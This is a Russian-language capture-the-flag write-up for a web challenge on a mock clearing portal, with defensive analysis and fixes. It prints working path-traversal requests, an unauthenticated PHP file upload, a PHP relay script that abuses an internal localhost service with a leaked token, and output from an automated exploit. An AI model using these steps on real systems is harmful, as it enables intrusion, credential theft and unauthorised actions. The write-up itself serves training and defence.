# Вложение

| | |
|---|---|
| **Платформа / Событие** | cybersec-in-fintech-2026 (CTF 365) |
| **Категория** | web |
| **Сложность** | easy |
| **Статус** | done |
| **Дата решения** | 04.12.2026 |
| **Ссылка на таск** | - |

## TL;DR

Суть таска:
1. легаси-файловый менеджер без авторизации даёт чтение/запись произвольных файлов
2. утечка кредов внутреннего контура
3. выпуск "итогового контрольного акта" через `SSRF` с локального хоста.

**Флаг:** `CTF365{l3g4cy_f1l3m4n4g3r_t0_1nt3rn4l_s34l}`

Цепочка в одной строке: `portal-core.js` -> `/js/filemanager/` (FileManager 0.8.1, `auth() = true`) -> `getfolder`/`download` с `../` -> `config/clearing-relay.json` (токен + `127.0.0.1:9091/v1/clearing/seal`) -> `add` PHP-файла в `uploads/` -> POST на seal с заголовком `X-Latis-Relay` -> `attestation_issued` -> `control_marker`.

## Recon

Нам дан сайт: портал "Латис" с публичным мониторингом расчётного контура
(`X-Powered-By: PHP/8.3.36`, роутер отдаёт статику, `404.php` на всё остальное).

![recon.png](recon.png)

На странице три точки входа:
- выгрузка сводки `/reports/daily.csv` — публичная, без логики;
- форма входа `/login.php` — "рабочее место оператора";
- клиентский скрипт `/assets/js/portal-core.js`.

Сразу замечаем 2 вектора атаки:
- Форма выгрузки файлов: `/assets/js/portal-core.js`
- Форма входа в аккаунт: `/login.php`

Вектор с `login.php` тупиковый: `POST` всегда отвечает `401` со статичной ошибкой, на сервере нет ни сессий, ни обработки учётных данных (это видно позже из исходника). Реальная жизнь — в первом векторе.

## Steps

### 1. Анализируем первый вектор

Переходим на `/assets/js/portal-core.js` и видим:

```js
(() => {
  const operatorEditor = {
    component: 'ckeditor',
    skin: 'operator-light',
    locale: 'ru',
    options: {
      height: 420,
      allowedContent: false,
      filebrowserBrowseUrl: '/js/filemanager/index.php?langCode=ru&mode=iframe',
      filebrowserUploadUrl: '/js/filemanager/connectors/php/filemanager.php',
      filebrowserImageBrowseUrl: '/js/filemanager/index.php?langCode=ru&mode=iframe&type=images'
    }
  };
  // ...далее рендер табов "Обзор / Реестр / Документы / События", график и фильтр событий — к уязвимости отношения не имеют
})();
```

Но ключевое здесь это:

```js
filebrowserBrowseUrl: '/js/filemanager/index.php?langCode=ru&mode=iframe',
filebrowserUploadUrl: '/js/filemanager/connectors/php/filemanager.php',
filebrowserImageBrowseUrl: '/js/filemanager/index.php?langCode=ru&mode=iframe&type=images'
```

Получается мы работаем с `CKEditor`, к которому подключён легаси-файловый менеджер — `/js/filemanager/index.php` честно подписывается: **FileManager 0.8.1 Core Five legacy component**. В интерфейсе менеджера две папки: `/js/filemanager/` и `/js/filemanager/uploads/`, кнопка `Upload files` и загрузка файлов через `Download`.

![fig2.png](fig2.png)

А в исходном коде видим:
```html
<script src="/js/filemanager/scripts/manager.js"></script>
```


### 2. API коннектора

![fig1.png](fig1.png)

`/js/filemanager/scripts/manager.js` показывает, как UI общается с сервером:

```js
const endpoint = '/js/filemanager/connectors/php/filemanager.php';
// листинг папки
fetch(`${endpoint}?mode=getfolder&path=${encodeURIComponent(current)}`)
// скачивание файла
a.href = `${endpoint}?mode=download&path=${encodeURIComponent(current + file.Name)}`;
// загрузка файла
form.append('mode', 'add');
form.append('currentpath', current);
form.append('newfile', e.target.files[0]);
```

То есть коннектор умеет `getfolder` / `download` / `add` / `delete`,
а путь `path` передаётся как есть.
Проверяем, что он умеет выходить за пределы upload-каталога, узнав листинг `/`:

```bash
curl -s "http://89.108.127.99:8094/js/filemanager/connectors/php/filemanager.php?mode=getfolder&path=/" | jq
{
  "Path": "/",
  "Files": [
    {
      "Name": "404.php",
      "Type": "file",
      "Size": 562,
      "Modified": "15.10.2026 07:44"
    },
    {
      "Name": "index.php",
      "Type": "file",
      "Size": 13137,
      "Modified": "15.10.2026 07:48"
    },
    {
      "Name": "login.php",
      "Type": "file",
      "Size": 1493,
      "Modified": "15.10.2026 07:44"
    },
    {
      "Name": "router.php",
      "Type": "file",
      "Size": 329,
      "Modified": "15.10.2026 07:44"
    },
    {
      "Name": "api",
      "Type": "folder",
      "Size": 0,
      "Modified": "15.10.2026 09:51"
    },
    {
      "Name": "assets",
      "Type": "folder",
      "Size": 0,
      "Modified": "15.10.2026 09:51"
    },
    {
      "Name": "js",
      "Type": "folder",
      "Size": 0,
      "Modified": "15.10.2026 09:51"
    },
    {
      "Name": "reports",
      "Type": "folder",
      "Size": 0,
      "Modified": "15.10.2026 09:51"
    }
  ],
  "Error": "",
  "Code": 0
}
```

Листинг всего вебрута без авторизации -- уже уязвимость. Но интереснее скачать исходники:

**Дальше идет объяснение почему возможен ШАГ-3, формально это не требовало доказательств, шаг 3 спокойно "щупается" руками**

> ```bash
> $ curl -s "http://89.108.127.99:8094/js/filemanager/connectors/php/filemanager.php?mode=download&path=/js/filemanager/filemanager.config.php"
> ```
> Листинг:
> 
> ```php
> <?php
> $upload = true;        # загрузка разрешена
> $overwrite = false;
> $imagesonly = false;   # НЕ только картинки => расширения не фильтруются
> 
> function auth(): bool
> {
>     return true;       # авторизация всегда true
> }
> ```
> 
> `auth()` — заглушка. Граница "операторский кабинет" существует только в интерфейсе.\
> Скачиваем сам класс коннектора
> (`mode=download&path=/js/filemanager/connectors/php/filemanager.class.php`):
> 
> ```php
> <?php
> 
> final class FileManager
> {
>     private array $get;
>     private array $post;
> 
>     public function __construct()
>     {
>         $this->get = $_GET;
>         $this->post = $_POST;
>     }
> 
>     private function reply(array $data, bool $textarea = false): void
>     {
>         header('Content-Type: ' . ($textarea ? 'text/html' : 'application/json') . '; charset=utf-8');
>         $body = json_encode($data, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
>         echo $textarea ? '<textarea>' . $body . '</textarea>' : $body;
>     }
> 
>     public function handle(): void
>     {
>         $mode = $this->post['mode'] ?? $this->get['mode'] ?? '';
>         switch ($mode) {
>             case 'getfolder':
>             case 'getfolderchildren':
>                $this->folder();
>                 break;
>             case 'getinfo':
>                 $this->info();
>                 break;
>             case 'download':
>                 $this->download();
>                 break;
>             case 'add':
>                 $this->add();
>                 break;
>             case 'delete':
>                 $this->delete();
>                 break;
>             default:
>                 http_response_code(400);
>                 $this->reply(['Error' => 'Unknown mode', 'Code' => 400]);
>         }
>     }
> 
>     private function folder(): void
>     {
>         $folder = $_SERVER['DOCUMENT_ROOT'] . ($this->get['path'] ?? '/js/filemanager/');
>         if (!is_dir($folder) || !is_readable($folder)) {
>             http_response_code(404);
>             $this->reply(['Error' => 'Folder not found', 'Code' => 404]);
>             return;
>         }
>         $items = [];
>         foreach (scandir($folder) ?: [] as $name) {
>             if ($name === '.' || $name === '..' || str_starts_with($name, '.')) {
>                 continue;
>             }
>             $full = rtrim($folder, '/') . '/' . $name;
>             $items[] = [
>                 'Name' => $name,
>                 'Type' => is_dir($full) ? 'folder' : 'file',
>                 'Size' => is_file($full) ? filesize($full) : 0,
>                 'Modified' => date('d.m.Y H:i', filemtime($full)),
>             ];
>         }
>         usort($items, fn($a, $b) => strcmp($a['Type'], $b['Type']) ?: strcmp($a['Name'], $b['Name']));
>         $this->reply(['Path' => $this->get['path'] ?? '/js/filemanager/', 'Files' => $items, 'Error' => '', 'Code' => 0]);
>     }
> 
>     private function info(): void
>     {
>         $path = $_SERVER['DOCUMENT_ROOT'] . ($this->get['path'] ?? '');
>         if (!file_exists($path)) {
>             http_response_code(404);
>             $this->reply(['Error' => 'File not found', 'Code' => 404]);
>             return;
>         }
>         $this->reply([
>             'Path' => $this->get['path'] ?? '',
>             'Name' => basename($path),
>             'Type' => is_dir($path) ? 'folder' : 'file',
>             'Size' => is_file($path) ? filesize($path) : 0,
>             'Readable' => is_readable($path),
>             'Error' => '',
>             'Code' => 0,
>         ]);
>     }
> 
>     private function download(): void
>     {
>         $file = $_SERVER['DOCUMENT_ROOT'] . ($this->get['path'] ?? '');
>         if (!is_file($file) || !is_readable($file)) {
>             http_response_code(404);
>             $this->reply(['Error' => 'File not found', 'Code' => 404]);
>             return;
>         }
>         header('Content-Type: application/octet-stream');
>         header('Content-Disposition: attachment; filename="' . basename($file) . '"');
>         header('Content-Length: ' . filesize($file));
>         readfile($file);
>     }
> 
>     private function add(): void
>     {
>         global $upload, $overwrite, $imagesonly;
>         if (!$upload || !isset($_FILES['newfile']) || $_FILES['newfile']['error'] !== UPLOAD_ERR_OK) {
>             $this->reply(['Path' => '', 'Name' => '', 'Error' => 'Upload failed', 'Code' => 1], true);
>             return;
>         }
>         $currentpath = $this->post['currentpath'] ?? '/js/filemanager/';
>         $filename = basename((string) $_FILES['newfile']['name']);
>         if ($filename === '' || $filename === '.' || $filename === '..') {
>             $this->reply(['Path' => $currentpath, 'Name' => '', 'Error' => 'Invalid filename', 'Code' => 2], true);
>             return;
>         }
>         $file = $_SERVER['DOCUMENT_ROOT'] . $currentpath . $filename;
>         if ($imagesonly && !preg_match('/\.(png|jpe?g|gif|webp)$/i', $filename)) {
>             $this->reply(['Path' => $currentpath, 'Name' => $filename, 'Error' => 'Images only', 'Code' => 3], true);
>             return;
>         }
>         if (!$overwrite && file_exists($file)) {
>             $this->reply(['Path' => $currentpath, 'Name' => $filename, 'Error' => 'Already exists', 'Code' => 4], true);
>             return;
>         }
>         if (!move_uploaded_file($_FILES['newfile']['tmp_name'], $file)) {
>             $this->reply(['Path' => $currentpath, 'Name' => $filename, 'Error' => 'Write failed', 'Code' => 5], true);
>             return;
>         }
>         $this->reply(['Path' => $currentpath, 'Name' => $filename, 'Error' => '', 'Code' => 0], true);
>     }
> 
>     private function delete(): void
>     {
>         $path = $this->get['path'] ?? '';
>         $file = $_SERVER['DOCUMENT_ROOT'] . $path;
>         if (!is_file($file) || !is_writable($file)) {
>             http_response_code(404);
>             $this->reply(['Path' => $path, 'Error' => 'File not found', 'Code' => 404]);
>             return;
>         }
>         if (!unlink($file)) {
>             http_response_code(500);
>             $this->reply(['Path' => $path, 'Error' => 'Delete failed', 'Code' => 500]);
>             return;
>         }
>         $this->reply(['Path' => $path, 'Error' => '', 'Code' => 0]);
>     }
> 
> ```
> 
> 
> А теперь обращаем внимание на то, как он работает с путями:
> 
> ```php
> private function folder(): void
> {
>     $folder = $_SERVER['DOCUMENT_ROOT'] . ($this->get['path'] ?? '/js/filemanager/');
>     if (!is_dir($folder) || !is_readable($folder)) { /* 404 */ }
>     foreach (scandir($folder) ?: [] as $name) { /* ... */ }
> }
> 
> private function download(): void
> {
>     $file = $_SERVER['DOCUMENT_ROOT'] . ($this->get['path'] ?? '');
>     if (!is_file($file) || !is_readable($file)) { /* 404 */ }
>     // ... readfile($file)
> }
> 
> private function add(): void
> {
>     $file = $_SERVER['DOCUMENT_ROOT'] . $currentpath . $filename;   // basename имени, путь не проверяется
>     if ($imagesonly && !preg_match('/\.(png|jpe?g|gif|webp)$/i', $filename)) { /* ... */ }  // $imagesonly = false
>     if (!move_uploaded_file($_FILES['newfile']['tmp_name'], $file)) { /* ... */ }
> }
> ```

Главное, что в итоге знаем это:

- Путь собирается конкатенацией `DOCUMENT_ROOT . path` — ни `realpath()`,
  ни проверки "начинается ли с upload-каталога".
- Функции PHP (`is_dir`, `scandir`, `readfile`, `move_uploaded_file`)
  спокойно разрешают `..` — значит,
- `path=/js/filemanager/../../../` уводит нас выше корня сайта.

А также листинг `/`:


### 3. Path traversal: поднимаемся выше docroot

```bash
$ curl -s "http://89.108.127.99:8094/js/filemanager/connectors/php/filemanager.php?mode=getfolder&path=/js/filemanager/../../../" | jq
{
  "Path": "/js/filemanager/../../../",
  "Files": [
    {
      "Name": "config",
      "Type": "folder",
      "Size": 0,
      "Modified": "15.10.2026 09:51"
    },
    {
      "Name": "public",
      "Type": "folder",
      "Size": 0,
      "Modified": "15.10.2026 09:51"
    }
  ],
  "Error": "",
  "Code": 0
}```

Структура приложения: `public/` — это docroot (то, что мы видели листингом `/`),
а рядом с ним лежит `config/` — то самое "внутреннее окружение",
которого нет в вебруте.

**Дальше идет объяснение того, как можно обосновать что является docroot**

> Косвенное подтверждение — `/api/overview.php`:
> 
> ```
> curl -s "http://89.108.127.99:8094/js/filemanager/connectors/php/filemanager.php?mode=d> ownload&path=/js/filemanager/../../../public/api/overview.php"
> ```
> 
> ```php
> <?php
> 
> require_once dirname(__DIR__, 2) . '/config/ProjectConfiguration.class.php';
> header('Content-Type: application/json; charset=utf-8');
> header('Cache-Control: no-store');
> echo json_encode(ProjectConfiguration::publicSnapshot(), JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
> ```
> 
Отсюда и вывод: `__DIR__` = `public/api`,\
значит config лежит на уровень выше docroot. Читаем оба файла:
 
```bash
$ curl -s "http://89.108.127.99:8094/js/filemanager/connectors/php/filemanager.php?mode=download&path=/js/filemanager/../../../config/ProjectConfiguration.class.php"
final class ProjectConfiguration
{
    public const ACTIVE_CYCLE = 'LTS-2610-047';
    public const RELAY_ENDPOINT = 'http://127.0.0.1:9091/v1/clearing/seal';
    public const RELAY_HEADER = 'X-Latis-Relay';
    public const RELAY_OPERATION = 'issue_attestation';
    ...
}

$ curl -s "http://89.108.127.99:8094/js/filemanager/connectors/php/filemanager.php?mode> =download&path=/js/filemanager/../../../config/clearing-relay.json"
{
  "bridge_id": "latis-operator-console",
  "relay_token": "latis-ops-26-10-fa72dd90-a861-4f2e-9ad9-f726b3b1c26a",
  "protocol": "POST JSON",
  "expected_header": "X-Latis-Relay",
  "payload": { "cycle_id": "LTS-2610-047", "operation": "issue_attestation" }
}
```

Картина ясна: "итоговый акт контрольной сверки"
(тот самый неопубликованный документ из легенды) выпускается запросом к сервису
`127.0.0.1:9091` с заголовком `X-Latis-Relay` и токеном из этого JSON.
Проверяем, доступен ли seal снаружи:

```bash
$ curl -s -m 8 -o /dev/null -w "%{http_code}\n" http://89.108.127.99:9091/v1/clearing/seal
000        # таймаут: порт не проброшен наружу
```

Порт слушает только localhost, SSRF-синка в публичном коде нет. Значит, POST должен сделать сам хост.

### 4. Загружаем PHP-скрипт во внутренний контур

Из `filemanager.config.php` мы уже знаем: `$upload = true`, `$imagesonly = false`, `auth() = true`. Расширение не проверяется вообще (проверка есть только внутри ветки `if ($imagesonly && ...)`), путь загрузки — `DOCUMENT_ROOT . currentpath . basename(name)`. Загружаем PHP-файл:

```bash
$ curl -s -X POST "http://89.108.127.99:8094/js/filemanager/connectors/php/filemanager.php" \
    -F "mode=add" \
    -F "currentpath=/js/filemanager/uploads/" \
    -F "newfile=@poc_test.php;filename=poc_test.php"
<textarea>{"Path":"/js/filemanager/uploads/","Name":"poc_test.php","Error":"","Code":0}</textarea>
```

Пейлоад — "одноразовый релей": читает креды из `config/` (путь вычисляется от `DOCUMENT_ROOT`, ничего не хардкодим), POST-ит их на `127.0.0.1:9091/v1/clearing/seal` с заголовком `X-Latis-Relay` и печатает ответ:

```php
<?php
$cfg = json_decode(@file_get_contents(dirname($_SERVER['DOCUMENT_ROOT']) . '/config/clearing-relay.json'), true);
$endpoint = 'http://127.0.0.1:9091/v1/clearing/seal';   // в PoC берётся из ProjectConfiguration.class.php
$ch = curl_init($endpoint);
curl_setopt_array($ch, [
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => json_encode($cfg['payload']),
    CURLOPT_HTTPHEADER => ['Content-Type: application/json', 'X-Latis-Relay: ' . $cfg['relay_token']],
    CURLOPT_RETURNTRANSFER => true,
]);
echo json_encode(['resp' => curl_exec($ch), 'code' => curl_getinfo($ch, CURLINFO_HTTP_CODE)]);
```

Файл в `uploads/` исполняется PHP-интерпретатором (`router.php` отдает статику, всё, что `.php`, уходит в PHP-FPM). Запускаем:

```bash
$ curl -s "http://89.108.127.99:8094/js/filemanager/uploads/poc_a1b2c3d4.php"
{"code":200,"resp":"{\"cycle_id\":\"LTS-2610-047\",\"result\":\"attestation_issued\",\"control_marker\":\"CTF365{l3g4cy_f1l3m4n4g3r_t0_1nt3rn4l_s34l}\"}"}
```

Seal-сервис принял запрос с localhost (для него наш скрипт — "легитимный локальный процесс"), проверил только наличие заголовка `X-Latis-Relay` с токеном и выдал аттестат. Флаг — в поле `control_marker`:

```
CTF365{l3g4cy_f1l3m4n4g3r_t0_1nt3rn4l_s34l}
```

### 5. Чистим за собой

В коннекторе есть `mode=delete` — используем его для своего файла, чтобы не оставлять на общем стенде мусор:

```bash
$ curl -s ".../filemanager.php?mode=delete&path=/js/filemanager/uploads/poc_a1b2c3d4.php"
{"Path":"/js/filemanager/uploads/poc_a1b2c3d4.php","Error":"","Code":0}
```

Чужие файлы (`shell.php`, `relay_*.php` и прочее в `uploads/` — следы других команд) не трогаем.

Вся цепочка автоматизирована: `python3 exploit.py` (см. [Artifacts](#artifacts)).

## Why it works

Ментальная модель: **чему именно приложение доверяло**, почему защита не сработала, к какому классу bypass'ов это относится. Этот блок — главный: команды воспроизводит любой, понимание — нет.

**1. Коннектор доверял клиентскому пути.** `DOCUMENT_ROOT . $path` без `realpath()`-проверки «путь внутри upload-каталога». Единственная «защита» — то, что UI менеджера показывает только две папки. Это классика **CWE-23/CWE-22**: base directory не закреплён, `..` проходит свободно. Категория bypass — «авторизация в UI ≠ авторизация в API»: мы обошли интерфейс и общались с коннектором напрямую, как это делал бы CKEditor.

**2. Приложение доверяло факту загрузки, а не содержимому.** Фильтр расширений написан, но спрятан за `$imagesonly = false`, а `auth()` — заглушка, возвращающая `true`. Класс — **CWE-434**: unrestricted upload. Обход тут не нужен — защита декоративная. Итог: PHP-файл в каталоге, который обрабатывается интерпретатором → примитивный RCE (по сути единственный SSRF-синк на стенде).

**3. Внутренний сервис доверял сети, а не вызывающему.** `9091` поднят на `127.0.0.1`, поэтому «достать» его снаружи нельзя — разработка считала это границей доверия. Аутентификация — наличие заголовка `X-Latis-Relay` с токеном, лежащим в JSON рядом с кодом. Класс — **CWE-918 в связке с CWE-798/538**: SSRF до внутреннего API + креды в читаемом файле. Сетевая изоляция («внутренний контур») была единственной линией, и traversal+upload её проткнули: с точки зрения seal запрос пришёл с легитимного localhost.

**4. Почему это easy.** Каждый шаг по отдельности тривиален, но платформа построена как цепочка «доверие поверх доверия»: legacy-компонент из 2010-х подключён к порталу клиринговой системы, креды для внутреннего сервиса лежат в соседнем каталоге, а сам сервис не проверяет, *кто* именно его вызывает. Любое одно звено с нормальной проверкой разорвало бы цепочку.

## Defense

Как закрыть такую дыру правильно (конкретный механизм, а не «валидировать ввод»).

1. **Контейнмент путей в коннекторе.** Хардкод базового каталога и проверка через `realpath()`:
   ```php
   $base = realpath($uploadDir);
   $target = realpath($base . '/' . ltrim($path, '/'));
   if ($target === false || !str_starts_with($target, $base . DIRECTORY_SEPARATOR)) {
       http_response_code(403); exit;
   }
   ```
   Плюс нормализация до проверок: отказ от путей с `..` и NUL на входе. Это закрывает чтение/запись вне sandbox.

2. **Убрать исполнение PHP из upload-каталогов.** На уровне веб-сервера: `location ^~ /js/filemanager/uploads/ { try_files $uri =403; }` (nginx не передаёт `.php` в fastcgi из этого location), для Apache — `php_admin_flag engine off` в `vhost`. Файлы хранить **вне docroot** и отдавать через контроллер, который сам решает, что можно отдать. Имена файлов — случайные, расширение по whitelist на сервере + проверка MIME через `finfo_file()`.

3. **Настоящая авторизация коннектора.** CKEditor-интеграция должна требовать сессию оператора (`session_start()` + проверка роли), а `filebrowser*Url` — подписанные одноразовые токены. Легаси-компоненты не подключать к продуктовому контуру вовсе: FileManager 0.8.1 выкинуть или заменить на поддерживаемый компонент.

4. **Внутренний сервис не должен доверять localhost.** seal-эндпоинт: mTLS или подпись запроса (HMAC с секретом из secret-manager, а не из JSON рядом с кодом), проверка identity вызывающего сервиса, сетевые политики (кто *вообще* может открывать соединение на 9091). Токен `clearing-relay.json` убрать из файловой системы приложения в переменные окружения/secret store, ротировать — он скомпрометирован по определению, если когда-либо лежал рядом с docroot.

5. **Мониторинг как вторая линия.** Алерт на `scandir/readfile` с `../` в query (логировать пути коннектора), на появления исполняемых файлов в upload-каталогах (inotify), на POST-запросы к seal из неожиданных процессов. Это не заменяет пункты 1–4, но делает эксплуатацию громкой.

## Artifacts

- `exploit.py` — PoC: полная цепочка одной командой (`pip install requests; python3 exploit.py --target http://89.108.127.99:8094`), с очисткой за собой
- `fig2.png` — ui-файл менеджера
- `fig1.png` — api
- `recon.png` — скриншот публичного портала
- `EXPLANATION.md` — теория по классам уязвимостей (path traversal / unrestricted upload / SSRF)

Вывод прогона PoC:

```
$ python3 exploit.py
[*] 1/7    портал доступен (200), X-Powered-By: PHP/8.3.36
[*] 2/7    portal-core.js: CKEditor -> /js/filemanager/ (FileManager 0.8.1, legacy)
[*] 3/7    traversal ок, выше docroot: ['config', 'public']
[*] 4/7    ProjectConfiguration: RELAY_ENDPOINT = http://127.0.0.1:9091/v1/clearing/seal
[*] 5/7    clearing-relay.json: token = latis-ops-26-10-fa72dd90…, header = X-Latis-Relay
[*] 6/7    PHP-скрипт загружен: /js/filemanager/uploads/poc_97347fc6.php
[*] 7/7    seal: http=200, result=attestation_issued

==============================================================
cycle_id       : LTS-2610-047
result         : attestation_issued
control_marker : CTF365{l3g4cy_f1l3m4n4g3r_t0_1nt3rn4l_s34l}
==============================================================
[*] cleanup: poc_97347fc6.php удалён (HTTP 404)
```

## References

- [PortSwigger: File path traversal](https://portswigger.net/web-security/file-path-traversal) — методика и обходы фильтров `../`
- [PortSwigger: Web shell via file upload](https://portswigger.net/web-security/file-upload) — почему upload-каталоги нельзя отдавать интерпретатору
- [PortSwigger: SSRF](https://portswigger.net/web-security/ssrf) — класс «внутренние сервисы как цель SSRF»
- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html) — whitelist расширений, хранение вне docroot, отключение engine
- [OWASP: Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)
- [OWASP: Unrestricted File Upload](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- [CWE-23](https://cwe.mitre.org/data/definitions/23.html) / [CWE-434](https://cwe.mitre.org/data/definitions/434.html) / [CWE-918](https://cwe.mitre.org/data/definitions/918.html) / [CWE-798](https://cwe.mitre.org/data/definitions/798.html)
